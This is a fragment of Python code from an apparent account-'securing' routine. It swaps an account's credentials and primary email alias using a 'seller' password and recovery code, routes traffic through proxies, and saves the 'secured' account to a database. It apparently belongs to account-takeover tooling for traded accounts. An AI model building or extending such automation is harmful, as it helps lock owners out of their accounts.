                        password=ms.get("password") or seller_password,
                        recovery_code=ms.get("recovery_code"),
                        security_email=ms.get("security_email"),
                        error="authpwd secure did not produce new credentials",
                        credentials_changed=replaced,
                        primary_email=primary,
                        primary_alias_replaced=replaced,
                    )

                final_time = time() - initialTime
                account_id = uuid.uuid4().hex
                with DBConnection() as database:
                    database.add_secured_account(account_id, dsecured)
                return await build_account_embeds(dsecured, final_time, account_id)
            except Exception as exc:
                logging.exception("recovery_secure authpwd failed for %s", email)
                if is_proxy_transport_error(exc):
                    return _failure_result(
                        email,
                        f"Network error during authenticator secure ({exc.__class__.__name__}). Retry.",
                        password=seller_password,
                        error=str(exc) or exc.__class__.__name__,
                    )
                raise
            finally:
                await close_session(session)

    logging.error("recovery_secure unknown method=%s email=%s", method, email)
    return _failure_result(email, f"Unknown secure method: {method}")
